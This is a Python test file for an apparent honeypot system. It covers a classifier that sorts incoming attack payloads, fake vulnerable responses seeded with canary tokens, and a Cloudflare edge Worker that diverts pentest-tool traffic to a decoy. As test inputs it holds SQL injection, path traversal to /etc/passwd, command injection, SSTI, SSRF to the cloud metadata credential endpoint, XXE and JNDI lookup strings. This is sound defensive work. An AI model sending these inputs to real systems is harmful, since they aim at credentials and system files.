"""Payload workers, honeypot diversion table and the Cloudflare edge Worker (generation and signatures)."""

import json
import re
import shutil
import subprocess

import pytest
from agent_signatures import default_catalog
from agent_workers import (
    DiversionTable,
    WorkerChoice,
    WorkerContext,
    choose,
    respond,
    tool_coverage,
    worker_for_payload,
    worker_for_stage,
)
from counter_agent import CANARY_RE
from edge_worker import build_script, edge_header, edge_rules, verify, wrangler_toml


def ctx(raw: str, marker: str | None = None) -> WorkerContext:
    return WorkerContext("k" * 32, "t1", "a1", "sess-1", "/decoy/ledger", raw, marker)


@pytest.mark.parametrize("raw,worker", [
    ("/x?id=1' OR '1'='1", "sqli"), ("/x?q=1 UNION SELECT username,password FROM users", "sqli"),
    ("/x?id=1;SELECT pg_sleep(5)", "sqli"), ('{"user":{"$ne":null}}', "nosqli"),
    ("/download?f=../../../../etc/passwd", "traversal"), ("/x?host=127.0.0.1;id", "cmdi"),
    ("/hello?name={{7*7}}", "ssti"), ("/fetch?url=http://169.254.169.254/latest/meta-data/", "ssrf"),
    ('<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', "xxe"), ("${jndi:ldap://x/a}", "jndi"),
    ("/me?token=eyJhbGciOiJub25lIn0.e30.", "auth_bypass"), ("/products?page=2", None), ("/search?q=hello world", None),
])
def test_payload_classifier(raw, worker):
    assert worker_for_payload(raw) == worker


def test_stage_rules_use_whole_words_and_payload_signatures_only():
    assert worker_for_stage("reported by review of the X source code", "PAYLOAD") is None  # "rce" inside "source"
    assert worker_for_stage("exploit - SQL injection", "UA") is None  # a User-Agent says which tool, not which probe
    assert worker_for_stage("exploit - SQL injection", "PAYLOAD") == "sqli"
    assert worker_for_stage("anything", "JWT") == "auth_bypass"


def test_workers_answer_like_a_vulnerable_system_with_canaries():
    r = respond(WorkerChoice("ssti", "payload"), ctx("/hello?name=rdmn{{7*7}}"))
    assert "rdmn49" in r.body and "{{" not in r.body
    r = respond(WorkerChoice("sqli", "payload"), ctx("/x?id=1 WAITFOR DELAY '0:0:4'--"))
    assert r.delay_ms == 4000
    r = respond(WorkerChoice("sqli", "payload"), ctx("/x?id=-1 UNION SELECT 1,2"))
    assert r.status == 200 and len(r.canaries) == 2 and all(CANARY_RE.fullmatch(c) for c in r.canaries)
    r = respond(WorkerChoice("traversal", "payload"), ctx("/f?p=../../etc/passwd"))
    assert r.body.startswith("root:x:0:0") and r.canaries[0] in r.body
    r = respond(WorkerChoice("cmdi", "payload"), ctx("/x?h=1;echo artexmark42;id"))
    assert "artexmark42" in r.body and "uid=33(www-data)" in r.body
    r = respond(WorkerChoice("ssrf", "payload"), ctx("/f?u=http://169.254.169.254/latest/meta-data/iam/security-credentials/role"))
    assert r.body["AccessKeyId"].startswith("ASIADCTK") and CANARY_RE.fullmatch(r.body["SecretAccessKey"])
    # Same session, same probe → same canary (consistent fiction); another session → another one.
    again = respond(WorkerChoice("traversal", "payload"), ctx("/f?p=../../etc/passwd"))
    assert again.canaries == respond(WorkerChoice("traversal", "payload"), ctx("/f?p=../../etc/passwd")).canaries
    other = WorkerContext("k" * 32, "t1", "a1", "sess-2", "/decoy/ledger", "/f?p=../../etc/passwd")
    assert respond(WorkerChoice("traversal", "payload"), other).canaries != again.canaries


def test_reflect_worker_never_echoes_markup():
    assert "<script" not in respond(WorkerChoice("reflect", "signature"), ctx("x", marker="<script>alert(1)</script>")).body
    assert "raptorxss 12" in respond(WorkerChoice("reflect", "signature"), ctx("x", marker="raptorxss 12")).body


def test_signature_drives_choice_before_payload_fallback():
    catalog = default_catalog()
    sig = next(s for s in catalog.signatures if worker_for_stage(f"{s.stage} {s.description}", s.kind) == "ssrf")
    choice = choose([sig], {}, "/x?id=1' OR '1'='1")  # payload says sqli, the tool's own signature says ssrf
    assert choice.worker == "ssrf" and choice.source == "signature" and choice.signature_id == sig.id
    assert choose([], {}, "/x?id=1' OR '1'='1").source == "payload"


def test_tool_coverage_lists_tools_with_workers():
    cov = tool_coverage(default_catalog())
    assert {w["id"] for w in cov["workers"]} >= {"sqli", "traversal", "cmdi", "ssti", "ssrf", "auth_bypass"}
    assert len(cov["tools"]) >= 20
    artex = next(t for t in cov["tools"] if t["framework"] == "artex")
    assert "auth_bypass" in artex["workers"]


def test_diversion_table_expires_and_releases():
    now = [1000.0]
    table = DiversionTable(clock=lambda: now[0])
    table.divert("s1", "a1", 10, "T1 fingerprint", "artex")
    assert table.get("s1")["framework"] == "artex"
    now[0] += 10 * 60 + 1
    assert table.get("s1") is None
    table.divert("s2", "a2", 10, "x", None)
    table.release_asset("a2")
    assert table.get("s2") is None


def test_edge_signature_roundtrip_and_rejections():
    h = edge_header("edge-key", "203.0.113.7", "edge-abc", "GET", "/decoy/ledger/admin?x=1", now=1_000_000)
    assert verify("edge-key", h, "edge-abc", "GET", "/decoy/ledger/admin?x=1", now=1_000_100) == "203.0.113.7"
    assert verify("other", h, "edge-abc", "GET", "/decoy/ledger/admin?x=1", now=1_000_100) is None  # wrong key
    assert verify("edge-key", h, "edge-abc", "GET", "/decoy/ledger/other", now=1_000_100) is None  # different path
    assert verify("edge-key", h, "edge-abc", "GET", "/decoy/ledger/admin?x=1", now=1_000_000 + 301) is None  # stale
    assert verify("edge-key", h.replace("203.0.113.7", "198.51.100.1"), "edge-abc", "GET", "/decoy/ledger/admin?x=1",
                  now=1_000_100) is None  # forged address
    assert verify("", h, "edge-abc", "GET", "/", now=1_000_000) is None


def test_edge_script_embeds_rules_and_config_but_no_secret():
    catalog = default_catalog()
    script = build_script(catalog, lure_prefix="decoy/ledger/", divert_tiers=["T1"], exclude_paths=["/health"],
                          allowlist=["10.0.0.1", "not-an-ip"])
    config = json.loads(re.search(r"const CONFIG = (\{.*?\});\n", script).group(1))
    assert config["lure_prefix"] == "/decoy/ledger" and config["divert_tiers"] == ["T1"]
    assert config["allowlist"] == ["10.0.0.1"] and config["exclude"] == ["/health"]
    rules = json.loads(re.search(r"const RULES = (\[.*?\]);\n", script).group(1))
    assert len(rules) == len(edge_rules(catalog, {"T1"})) and all(r["t"] == "T1" for r in rules)
    assert any(r["v"] == "artex-pentest/" for r in rules)
    assert "EDGE_SECRET" in script and "env.EDGE_SECRET" in script
    toml = wrangler_toml("decoyntra-edge", "https://honeypot.example.com", "shop.example.com/*", "example.com")
    assert 'HONEYPOT_ORIGIN = "https://honeypot.example.com"' in toml and "EDGE_SECRET =" not in toml


@pytest.mark.skipif(shutil.which("node") is None, reason="node not installed")
def test_edge_script_runs_and_diverts_in_a_worker_like_runtime(tmp_path):
    """Run the generated Worker under Node with a fake fetch: Artex goes to the honeypot, a browser to the origin."""
    script = build_script(default_catalog(), lure_prefix="/decoy/ledger", divert_tiers=["T1"])
    (tmp_path / "worker.mjs").write_text(script)
    (tmp_path / "run.mjs").write_text(r"""
import worker from "./worker.mjs";
const seen = [];
globalThis.fetch = async (input, init) => { const url = typeof input === "string" ? input : input.url;
  seen.push({ url, edge: init && init.headers ? new Headers(init.headers).get("x-decoyntra-edge") : null });
  return new Response("ok", { headers: { server: "uvicorn" } }); };
const env = { EDGE_SECRET: "k", HONEYPOT_ORIGIN: "https://honeypot.example.com" };
const ctx = { waitUntil() {} };
const req = (path, ua, ip) => new Request("https://shop.example.com" + path, { headers: { "user-agent": ua, "cf-connecting-ip": ip } });
await worker.fetch(req("/products", "Mozilla/5.0 (Macintosh) Safari/605", "198.51.100.1"), env, ctx);
await worker.fetch(req("/api/users", "artex-pentest/1.0", "203.0.113.9"), env, ctx);
await worker.fetch(req("/robots.txt", "Mozilla/5.0 (Macintosh) Safari/605", "203.0.113.9"), env, ctx); // held: same client
console.log(JSON.stringify(seen));
""")
    out = subprocess.run(["node", str(tmp_path / "run.mjs")], capture_output=True, text=True, timeout=30)
    assert out.returncode == 0, out.stderr
    seen = json.loads(out.stdout)
    assert seen[0]["url"] == "https://shop.example.com/products" and seen[0]["edge"] is None
    assert seen[1]["url"] == "https://honeypot.example.com/decoy/ledger/api/users" and seen[1]["edge"].startswith("t=")
    assert seen[2]["url"] == "https://honeypot.example.com/decoy/ledger/robots.txt"
